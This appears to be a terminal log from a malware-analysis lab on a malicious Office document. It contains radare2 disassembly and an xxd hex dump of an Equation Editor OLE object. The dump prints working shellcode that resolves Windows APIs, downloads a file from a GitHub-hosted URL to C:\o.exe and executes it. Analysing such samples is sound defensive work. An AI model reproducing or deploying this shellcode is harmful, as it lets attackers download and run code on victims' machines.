│           0x00000da3      0000           add byte [eax], al
│           0x00000da5      0000           add byte [eax], al
│           0x00000da7      0000           add byte [eax], al
│           0x00000da9      0000           add byte [eax], al
│           0x00000dab      0000           add byte [eax], al
│           0x00000dad      0000           add byte [eax], al
│           0x00000daf      0000           add byte [eax], al
│           0x00000db1      0000           add byte [eax], al
│           0x00000db3      0000           add byte [eax], al
│           0x00000db5      0000           add byte [eax], al
│           0x00000db7      0000           add byte [eax], al
│           0x00000db9      0000           add byte [eax], al
│           0x00000dbb      0000           add byte [eax], al
│           0x00000dbd      0000           add byte [eax], al
│           0x00000dbf      0000           add byte [eax], al
│           0x00000dc1      0000           add byte [eax], al
│           0x00000dc3      0000           add byte [eax], al
│           0x00000dc5      0000           add byte [eax], al
│           0x00000dc7      0000           add byte [eax], al
│           0x00000dc9      0000           add byte [eax], al
│           0x00000dcb      0000           add byte [eax], al
│           0x00000dcd      0000           add byte [eax], al
│           0x00000dcf      0000           add byte [eax], al
│           0x00000dd1      0000           add byte [eax], al
│           0x00000dd3      0000           add byte [eax], al
│           0x00000dd5      0000           add byte [eax], al
│           0x00000dd7      0000           add byte [eax], al
│           0x00000dd9      0000           add byte [eax], al
│           0x00000ddb      0000           add byte [eax], al
│           0x00000ddd      0000           add byte [eax], al
│           0x00000ddf      0000           add byte [eax], al
│           0x00000de1      0000           add byte [eax], al
│           0x00000de3      0000           add byte [eax], al
│           0x00000de5      0000           add byte [eax], al
│           0x00000de7      0000           add byte [eax], al
│           0x00000de9      0000           add byte [eax], al
│           0x00000deb      0000           add byte [eax], al
│           0x00000ded      0000           add byte [eax], al
│           0x00000def      0000           add byte [eax], al
│           0x00000df1      0000           add byte [eax], al
│           0x00000df3      0000           add byte [eax], al
│           0x00000df5      0000           add byte [eax], al
│           0x00000df7      0000           add byte [eax], al
│           0x00000df9      0000           add byte [eax], al
│           0x00000dfb      0000           add byte [eax], al
│           0x00000dfd      0000           add byte [eax], al
│           0x00000dff      0000           add byte [eax], al
│           0x00000e01      0000           add byte [eax], al
│           0x00000e03      0000           add byte [eax], al
│           0x00000e05      0000           add byte [eax], al
│           0x00000e07      0000           add byte [eax], al
│           0x00000e09      0000           add byte [eax], al
│           0x00000e0b      0000           add byte [eax], al
│           0x00000e0d      0000           add byte [eax], al
│           0x00000e0f      0000           add byte [eax], al
│           0x00000e11      0000           add byte [eax], al
│           0x00000e13      0000           add byte [eax], al
│           0x00000e15      0000           add byte [eax], al
│           0x00000e17      0000           add byte [eax], al
│           0x00000e19      0000           add byte [eax], al
│           0x00000e1b      0000           add byte [eax], al
│           0x00000e1d      0000           add byte [eax], al
│           0x00000e1f      0000           add byte [eax], al
│           0x00000e21      0000           add byte [eax], al
│           0x00000e23      010500000000   add dword [0], eax
└           0x00000e29      0000           add byte [eax], al
..
[0x00000dd8]> quit

┌──(kali㉿kali)-[~/Downloads/c39-EmprisaMaldoc]
└─$ xxd temp.bin
00000000: 0105 0000 0200 0000 0b00 0000 4571 7561  ............Equa
00000010: 7469 6f6e 2e33 0000 0000 0000 0000 0000  tion.3..........
00000020: 0e00 00d0 cf11 e0a1 b11a e100 0000 0000  ................
00000030: 0000 0000 0000 0000 0000 003e 0003 00fe  ...........>....
00000040: ff09 0006 0000 0000 0000 0000 0000 0001  ................
00000050: 0000 0001 0000 0000 0000 0000 1000 0002  ................
00000060: 0000 0001 0000 00fe ffff ff00 0000 0000  ................
00000070: 0000 00ff ffff ffff ffff ffff ffff ffff  ................
00000080: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000090: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000000a0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000000b0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000000c0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000000d0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000000e0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000000f0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000100: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000110: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000120: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000130: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000140: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000150: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000160: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000170: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000180: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000190: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000001a0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000001b0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000001c0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000001d0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000001e0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000001f0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000200: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000210: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000220: ffff fffd ffff ff04 0000 00fe ffff ff05  ................
00000230: 0000 00fe ffff fffe ffff ffff ffff ffff  ................
00000240: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000250: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000260: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000270: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000280: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000290: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000002a0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000002b0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000002c0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000002d0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000002e0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000002f0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000300: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000310: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000320: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000330: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000340: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000350: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000360: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000370: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000380: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000390: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000003a0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000003b0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000003c0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000003d0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000003e0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000003f0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000400: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000410: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000420: ffff ff52 006f 006f 0074 0020 0045 006e  ...R.o.o.t. .E.n
00000430: 0074 0072 0079 0000 0000 0000 0000 0000  .t.r.y..........
00000440: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000450: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000460: 0000 0016 0005 00ff ffff ffff ffff ff02  ................
00000470: 0000 0002 ce02 0000 0000 00c0 0000 0000  ................
00000480: 0000 4600 0000 0000 0000 0000 0000 0070  ..F............p
00000490: f7de cf00 64d3 0103 0000 00c0 0300 0000  ....d...........
000004a0: 0000 0001 004f 006c 0065 0000 0000 0000  .....O.l.e......
000004b0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000004c0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000004d0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000004e0: 0000 000a 0002 01ff ffff ffff ffff ffff  ................
000004f0: ffff ff00 0000 0000 0000 0000 0000 0000  ................
00000500: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000510: 0000 0000 0000 0000 0000 0014 0000 0000  ................
00000520: 0000 0001 0043 006f 006d 0070 004f 0062  .....C.o.m.p.O.b
00000530: 006a 0000 0000 0000 0000 0000 0000 0000  .j..............
00000540: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000550: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000560: 0000 0012 0002 0101 0000 0003 0000 00ff  ................
00000570: ffff ff00 0000 0000 0000 0000 0000 0000  ................
00000580: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000590: 0000 0000 0000 0001 0000 0066 0000 0000  ...........f....
000005a0: 0000 0003 004f 0062 006a 0049 006e 0066  .....O.b.j.I.n.f
000005b0: 006f 0000 0000 0000 0000 0000 0000 0000  .o..............
000005c0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000005d0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000005e0: 0000 0012 0002 01ff ffff ff04 0000 00ff  ................
000005f0: ffff ff00 0000 0000 0000 0000 0000 0000  ................
00000600: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000610: 0000 0000 0000 0003 0000 0006 0000 0000  ................
00000620: 0000 00fe ffff ff02 0000 00fe ffff fffe  ................
00000630: ffff ff05 0000 0006 0000 0007 0000 0008  ................
00000640: 0000 0009 0000 000a 0000 000b 0000 000c  ................
00000650: 0000 000d 0000 000e 0000 00fe ffff ffff  ................
00000660: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000670: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000680: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000690: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000006a0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000006b0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000006c0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000006d0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000006e0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000006f0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000700: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000710: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000720: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000730: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000740: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000750: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000760: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000770: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000780: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000790: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000007a0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000007b0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000007c0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000007d0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000007e0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
000007f0: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000800: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000810: ffff ffff ffff ffff ffff ffff ffff ffff  ................
00000820: ffff ff01 0000 0208 0000 0000 0000 0000  ................
00000830: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000840: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000850: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000860: 0000 0001 00fe ff03 0a00 00ff ffff ff02  ................
00000870: ce02 0000 0000 00c0 0000 0000 0000 4617  ..............F.
00000880: 0000 004d 6963 726f 736f 6674 2045 7175  ...Microsoft Equ
00000890: 6174 696f 6e20 332e 3000 0c00 0000 4453  ation 3.0.....DS
000008a0: 2045 7175 6174 696f 6e00 0b00 0000 4571   Equation.....Eq
000008b0: 7561 7469 6f6e 2e33 00f4 39b2 7100 0000  uation.3..9.q...
000008c0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000008d0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000008e0: 0000 0000 0003 0001 0000 0000 0000 0000  ................
000008f0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000900: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000910: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000920: 0000 001c 0000 0002 00a8 c399 0200 0000  ................
00000930: 0000 0048 905d 006c 9c5b 0000 0000 0003  ...H.].l.[......
00000940: 0101 030a 0a01 085a 5ab8 44eb 7112 ba78  .......ZZ.D.q..x
00000950: 5634 1231 d08b 088b 098b 0966 83c1 3cff  V4.1.......f..<.
00000960: e190 9090 9090 9090 9090 9090 9090 9090  ................
00000970: 9090 9090 9014 2140 0000 0090 9090 9090  ......!@........
00000980: 9090 9090 9090 9090 9090 9090 9090 9090  ................
00000990: 9090 9090 9090 9090 9090 9090 9090 9090  ................
000009a0: 9090 9033 c964 8b41 308b 400c 8b70 14ad  ...3.d.A0.@..p..
000009b0: 96ad 8b58 108b 533c 03d3 8b52 7803 d38b  ...X..S<...Rx...
000009c0: 7220 03f3 33c9 41ad 03c3 8138 4765 7450  r ..3.A....8GetP
000009d0: 75f4 8178 0472 6f63 4175 eb81 7808 6464  u..x.rocAu..x.dd
000009e0: 7265 75e2 8b72 2403 f366 8b0c 4e49 8b72  reu..r$..f..NI.r
000009f0: 1c03 f38b 148e 03d3 33c9 5168 2e65 7865  ........3.Qh.exe
00000a00: 6843 3a5c 6f53 5251 6861 7279 4168 4c69  hC:\oSRQharyAhLi
00000a10: 6272 684c 6f61 6454 53ff d283 c40c 5950  brhLoadTS.....YP
00000a20: 5166 b945 0071 0075 0061 0074 0069 006f  Qf.E.q.u.a.t.i.o
00000a30: 006e 0020 004e 0061 0074 0069 0076 0065  .n. .N.a.t.i.v.e
00000a40: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000a50: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000a60: 0000 0020 0002 00ff ffff ffff ffff ffff  ... ............
00000a70: ffff ff00 0000 0000 0000 0000 0000 0000  ................
00000a80: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000a90: 0000 0000 0000 0004 0000 00b5 0200 0000  ................
00000aa0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000ab0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000ac0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000ad0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000ae0: 0000 0000 0000 00ff ffff ffff ffff ffff  ................
00000af0: ffff ff00 0000 0000 0000 0000 0000 0000  ................
00000b00: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000b10: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000b20: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000b30: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000b40: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000b50: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000b60: 0000 0000 0000 00ff ffff ffff ffff ffff  ................
00000b70: ffff ff00 0000 0000 0000 0000 0000 0000  ................
00000b80: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000b90: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000ba0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000bb0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000bc0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000bd0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000be0: 0000 0000 0000 00ff ffff ffff ffff ffff  ................
00000bf0: ffff ff00 0000 0000 0000 0000 0000 0000  ................
00000c00: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000c10: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000c20: 0000 006c 6c51 686f 6e2e 6468 7572 6c6d  ...llQhon.dhurlm
00000c30: 54ff d083 c410 8b54 2404 33c9 5166 b965  T......T$.3.Qf.e
00000c40: 4151 33c9 686f 4669 6c68 6f61 6454 686f  AQ3.hoFilhoadTho
00000c50: 776e 6c68 5552 4c44 5450 ffd2 33c9 8d54  wnlhURLDTP..3..T
00000c60: 2424 5151 52eb 4751 ffd0 83c4 1c33 c95a  $$QQR.GQ.....3.Z
00000c70: 5b53 5251 6878 6563 6188 4c24 0368 5769  [SRQhxeca.L$.hWi
00000c80: 6e45 5453 ffd2 6a05 8d4c 2418 51ff d083  nETS..j..L$.Q...
00000c90: c40c 5a5b 6865 7373 6183 6c24 0361 6850  ..Z[hessa.l$.ahP
00000ca0: 726f 6368 4578 6974 5453 ffd2 ffd0 e8b4  rochExitTS......
00000cb0: ffff ff68 7474 7073 3a2f 2f72 6177 2e67  ...https://raw.g
00000cc0: 6974 6875 6275 7365 7263 6f6e 7465 6e74  ithubusercontent
00000cd0: 2e63 6f6d 2f61 6363 6964 656e 7461 6c72  .com/accidentalr
00000ce0: 6562 656c 2f61 6363 6964 656e 7461 6c72  ebel/accidentalr
00000cf0: 6562 656c 2e63 6f6d 2f67 682d 7061 6765  ebel.com/gh-page
00000d00: 732f 7468 656d 652f 696d 6167 6573 2f74  s/theme/images/t
00000d10: 6573 742e 706e 6700 0000 0000 0000 0000  est.png.........
00000d20: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000d30: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000d40: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000d50: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000d60: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000d70: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000d80: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000d90: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000da0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000db0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000dc0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000dd0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000de0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000df0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000e00: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000e10: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000e20: 0000 0001 0500 0000 0000 00              ...........

[0x00000000]> s 0x961
[0x00000961]> aaaa
INFO: Analyze all flags starting with sym. and entry0 (aa)
INFO: Analyze imports (af@@@i)
INFO: Analyze symbols (af@@@s)
INFO: Analyze all functions arguments/locals (afva@@@F)
INFO: Analyze function calls (aac)
INFO: find and analyze function preludes (aap)
INFO: Analyze len bytes of instructions for references (aar)
INFO: Finding and parsing C++ vtables (avrr)
INFO: Analyzing methods (af @@ method.*)
INFO: Recovering local variables (afva@@@F)
INFO: Type matching analysis for all functions (aaft)
INFO: Propagate noreturn information (aanr)
INFO: Scanning for strings constructed in code (/azs)
INFO: Enable anal.types.constraint for experimental type propagation
[0x00000961]> pdf
ERROR: Cannot find function at 0x00000961
[0x00000961]> pd 40
            ;-- eip:
            0x00000961      90             nop
            0x00000962      90             nop
            0x00000963      90             nop
            0x00000964      90             nop
            0x00000965      90             nop
            0x00000966      90             nop
            0x00000967      90             nop
            0x00000968      90             nop
            0x00000969      90             nop
            0x0000096a      90             nop
            0x0000096b      90             nop
            0x0000096c      90             nop
            0x0000096d      90             nop
            0x0000096e      90             nop
            0x0000096f      90             nop
            0x00000970      90             nop
            0x00000971      90             nop
            0x00000972      90             nop
            0x00000973      90             nop
            0x00000974      90             nop
┌ 243: fcn.00000975 ();
│           0x00000975      1421           adc al, 0x21
│           0x00000977      40             inc eax
│           0x00000978      0000           add byte [eax], al
│           0x0000097a      009090909090   add byte [eax - 0x6f6f6f70], dl
│           0x00000980      90             nop
│           0x00000981      90             nop
│           0x00000982      90             nop
│           0x00000983      90             nop
│           0x00000984      90             nop
│           0x00000985      90             nop
│           0x00000986      90             nop
│           0x00000987      90             nop
│           0x00000988      90             nop
│           0x00000989      90             nop
│           0x0000098a      90             nop
│           0x0000098b      90             nop
│           0x0000098c      90             nop
│           0x0000098d      90             nop
│           0x0000098e      90             nop
│           0x0000098f      90             nop
[0x00000961]> s 0x00000975
[0x00000975]> pdf
┌ 243: fcn.00000975 ();
│           0x00000975      1421           adc al, 0x21
│           0x00000977      40             inc eax
│           0x00000978      0000           add byte [eax], al
│           0x0000097a      009090909090   add byte [eax - 0x6f6f6f70], dl
│           0x00000980      90             nop
│           0x00000981      90             nop
│           0x00000982      90             nop
│           0x00000983      90             nop
│           0x00000984      90             nop
│           0x00000985      90             nop
│           0x00000986      90             nop
│           0x00000987      90             nop
│           0x00000988      90             nop
│           0x00000989      90             nop
│           0x0000098a      90             nop
│           0x0000098b      90             nop
│           0x0000098c      90             nop
│           0x0000098d      90             nop
│           0x0000098e      90             nop
│           0x0000098f      90             nop
│           0x00000990      90             nop
│           0x00000991      90             nop
│           0x00000992      90             nop
│           0x00000993      90             nop
│           0x00000994      90             nop
│           0x00000995      90             nop
│           0x00000996      90             nop
│           0x00000997      90             nop
│           0x00000998      90             nop
│           0x00000999      90             nop
│           0x0000099a      90             nop
│           0x0000099b      90             nop
│           0x0000099c      90             nop
│           0x0000099d      90             nop
│           0x0000099e      90             nop
│           0x0000099f      90             nop
│           0x000009a0      90             nop
│           0x000009a1      90             nop
│           0x000009a2      90             nop
│           0x000009a3      33c9           xor ecx, ecx
│           0x000009a5      648b4130       mov eax, dword fs:[ecx + 0x30]
│           0x000009a9      8b400c         mov eax, dword [eax + 0xc]
│           0x000009ac      8b7014         mov esi, dword [eax + 0x14]
│           0x000009af      ad             lodsd eax, dword [esi]
│           0x000009b0      96             xchg eax, esi
│           0x000009b1      ad             lodsd eax, dword [esi]
│           0x000009b2      8b5810         mov ebx, dword [eax + 0x10]
│           0x000009b5      8b533c         mov edx, dword [ebx + 0x3c]
│           0x000009b8      03d3           add edx, ebx
│           0x000009ba      8b5278         mov edx, dword [edx + 0x78]
│           0x000009bd      03d3           add edx, ebx
│           0x000009bf      8b7220         mov esi, dword [edx + 0x20]
│           0x000009c2      03f3           add esi, ebx
│           0x000009c4      33c9           xor ecx, ecx
│           ; CODE XREFS from fcn.00000975 @ 0x9d0(x), 0x9d9(x), 0x9e2(x)
│     ┌┌┌─> 0x000009c6      41             inc ecx
│     ╎╎╎   0x000009c7      ad             lodsd eax, dword [esi]
│     ╎╎╎   0x000009c8      03c3           add eax, ebx
│     ╎╎╎   0x000009ca      813847657450   cmp dword [eax], 0x50746547 ; 'GetP'
│     └───< 0x000009d0      75f4           jne 0x9c6
│      ╎╎   0x000009d2      817804726f..   cmp dword [eax + 4], 0x41636f72 ; 'rocA'
│      └──< 0x000009d9      75eb           jne 0x9c6
│       ╎   0x000009db      8178086464..   cmp dword [eax + 8], 0x65726464 ; 'ddre'
│       └─< 0x000009e2      75e2           jne 0x9c6
│           0x000009e4      8b7224         mov esi, dword [edx + 0x24]
│           0x000009e7      03f3           add esi, ebx
│           0x000009e9      668b0c4e       mov cx, word [esi + ecx*2]
│           0x000009ed      49             dec ecx
│           0x000009ee      8b721c         mov esi, dword [edx + 0x1c]
│           0x000009f1      03f3           add esi, ebx
│           0x000009f3      8b148e         mov edx, dword [esi + ecx*4]
│           0x000009f6      03d3           add edx, ebx
│           0x000009f8      33c9           xor ecx, ecx
│           0x000009fa      51             push ecx
│           0x000009fb      682e657865     push 0x6578652e             ; '.exe'
│           0x00000a00      68433a5c6f     push 0x6f5c3a43             ; 'C:\\o'
│           0x00000a05      53             push ebx
│           0x00000a06      52             push edx
│           0x00000a07      51             push ecx
│           0x00000a08      6861727941     push 0x41797261             ; 'aryA'
│           0x00000a0d      684c696272     push 0x7262694c             ; 'Libr'
│           0x00000a12      684c6f6164     push 0x64616f4c             ; 'Load'
│           0x00000a17      54             push esp
│           0x00000a18      53             push ebx
│           0x00000a19      ffd2           call edx
│           0x00000a1b      83c40c         add esp, 0xc
│           0x00000a1e      59             pop ecx
│           0x00000a1f      50             push eax
│           0x00000a20      51             push ecx
│           0x00000a21      66b94500       mov cx, 0x45                ; 'E'
│       ┌─< 0x00000a25      7100           jno 0xa27
│       │   ; CODE XREF from fcn.00000975 @ 0xa25(x)
│      ┌└─> 0x00000a27      7500           jne 0xa29
│      │    ; CODE XREF from fcn.00000975 @ 0xa27(x)
│      └──> 0x00000a29      61             popal
│           0x00000a2a      00740069       add byte [eax + eax + 0x69], dh
│           0x00000a2e      006f00         add byte [edi], ch
│           0x00000a31      6e             outsb dx, byte [esi]
│           0x00000a32      0020           add byte [eax], ah
│           0x00000a34      004e00         add byte [esi], cl
│           0x00000a37      61             popal
│           0x00000a38      00740069       add byte [eax + eax + 0x69], dh
│           0x00000a3c      007600         add byte [esi], dh
│           0x00000a3f      650000         add byte gs:[eax], al
│           0x00000a42      0000           add byte [eax], al
│           0x00000a44      0000           add byte [eax], al
│           0x00000a46      0000           add byte [eax], al
│           0x00000a48      0000           add byte [eax], al
│           0x00000a4a      0000           add byte [eax], al
│           0x00000a4c      0000           add byte [eax], al
│           0x00000a4e      0000           add byte [eax], al
│           0x00000a50      0000           add byte [eax], al
│           0x00000a52      0000           add byte [eax], al
│           0x00000a54      0000           add byte [eax], al
│           0x00000a56      0000           add byte [eax], al
│           0x00000a58      0000           add byte [eax], al
│           0x00000a5a      0000           add byte [eax], al
│           0x00000a5c      0000           add byte [eax], al
│           0x00000a5e      0000           add byte [eax], al
│           0x00000a60      0000           add byte [eax], al
│           0x00000a62      0020           add byte [eax], ah
│           0x00000a64      0002           add byte [edx], al
└           0x00000a66      00ff           add bh, bh
[0x00000975]> agf

                        ┌────────────────────────────────────┐
                        │  0x975                             │
                        │ 243: fcn.00000975 ();              │
                        │ adc al, 0x21                       │
                        │ inc eax                            │
                        │ add byte [eax], al                 │
                        │ add byte [eax - 0x6f6f6f70], dl    │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ nop                                │
                        │ xor ecx, ecx                       │
                        │ mov eax, dword fs:[ecx + 0x30]     │
                        │ mov eax, dword [eax + 0xc]         │
                        │ mov esi, dword [eax + 0x14]        │
                        │ lodsd eax, dword [esi]             │
                        │ xchg eax, esi                      │
                        │ lodsd eax, dword [esi]             │
                        │ mov ebx, dword [eax + 0x10]        │
                        │ mov edx, dword [ebx + 0x3c]        │
                        │ add edx, ebx                       │
                        │ mov edx, dword [edx + 0x78]        │
                        │ add edx, ebx                       │
                        │ mov esi, dword [edx + 0x20]        │
                        │ add esi, ebx                       │
                        │ xor ecx, ecx                       │
                        └────────────────────────────────────┘
                            v
                            │
                            └──────────────┐
                                           │
                                           │
                                           │
         ┌─────────────────────────────────┘
┌──────────┐
│┌─────────│─┐
││┌────────│─│─┐
│││      │ │ │ │
│││┌───────────────────────────────────────────────────────────────┐
││││  0x9c6                                                        │
││││ ; CODE XREFS from fcn.00000975 @ 0x9d0(x), 0x9d9(x), 0x9e2(x) │
││││ inc ecx                                                       │
││││ lodsd eax, dword [esi]                                        │
││││ add eax, ebx                                                  │
││││ ; 'GetP'                                                      │
││││ cmp dword [eax], 0x50746547                                   │
││││ jne 0x9c6                                                     │
│││└───────────────────────────────────────────────────────────────┘
│││        f t
│││        │ │
││└──────────┘
││         └────┐
││              │
││          ┌────────────────────────────────────┐
││          │  0x9d2                             │
││          │ ; 'rocA'                           │
││          │ cmp dword [eax + 4], 0x41636f72    │
││          │ jne 0x9c6                          │
││          └────────────────────────────────────┘
││                t f
││                │ │
│└────────────────┘ │
│               ┌───┘
│           ┌────────────────────────────────────┐
│           │  0x9db                             │
│           │ ; 'ddre'                           │
│           │ cmp dword [eax + 8], 0x65726464    │
│           │ jne 0x9c6                          │
│           └────────────────────────────────────┘
│                 t f
│                 │ │
└─────────────────┘ │
                  ┌─┘
                  │
              ┌─────────────────────────────────┐
              │  0x9e4                          │
              │ mov esi, dword [edx + 0x24]     │
              │ add esi, ebx                    │
              │ mov cx, word [esi + ecx*2]      │
              │ dec ecx                         │
              │ mov esi, dword [edx + 0x1c]     │
              │ add esi, ebx                    │
              │ mov edx, dword [esi + ecx*4]    │
              │ add edx, ebx                    │
              │ xor ecx, ecx                    │
              │ push ecx                        │
              │ ; '.exe'                        │
              │ push 0x6578652e                 │
              │ ; 'C:\\o'                       │
              │ push 0x6f5c3a43                 │
              │ push ebx                        │
              │ push edx                        │
              │ push ecx                        │
              │ ; 'aryA'                        │
              │ push 0x41797261                 │
              │ ; 'Libr'                        │
              │ push 0x7262694c                 │
              │ ; 'Load'                        │
              │ push 0x64616f4c                 │
              │ push esp                        │
              │ push ebx                        │
              │ call edx                        │
              │ add esp, 0xc                    │
              │ pop ecx                         │
              │ push eax                        │
              │ push ecx                        │
              │ ; 'E'                           │
              │ mov cx, 0x45                    │
